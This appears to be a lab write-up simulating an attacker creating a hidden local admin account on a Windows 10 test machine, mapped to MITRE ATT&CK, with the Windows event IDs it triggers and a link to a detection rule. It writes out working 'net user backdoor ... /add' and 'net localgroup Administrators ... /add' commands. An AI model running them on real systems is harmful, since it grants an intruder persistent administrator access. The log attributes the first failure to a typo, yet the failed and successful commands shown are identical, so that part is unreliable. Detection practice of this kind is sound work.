# Attack 02 - Malicious Local Account Creation

## MITRE ATT&CK
- **T1136.001 - Create Account: Local Account**
- **T1098 - Account Manipulation** (adding the account to Administrators)

## Objective
Simulate an attacker who has gained code execution on the victim creating a hidden local admin account for persistence.

## Target
- Windows 10 victim: `192.168.56.102`

## Commands

```powershell
net user backdoor P@ss1234! /add
net localgroup Administrators backdoor /add
```

## Attack Result

The account was created successfully, but the first attempt to add it to **Administrators** failed:
```
PS C:\Windows\system32> net localgroup Administrators backdoor /add
System error 1376 has occurred.
The specified local group does not exist.
```

This was a typo in the group name. Re-running with the correct name succeeded:
```
PS C:\Windows\system32> net localgroup Administrators backdoor /add
The command completed successfully.
```

![Backdoor account creation](../screenshots/backdoor-create.png)

## Notes
- `net user ... /add` triggers Windows Security event **4720** (a user account was created).
- `net localgroup Administrators ... /add` triggers event **4732** (a member was added to a security-enabled local group).
- The failed first attempt is left in on purpose — it reflects a real command error, not an attack technique, but it shows troubleshooting in the logs.

## Next
Detection: [detections/02-malicious-account-creation.spl.md](../detections/02-malicious-account-creation.spl.md)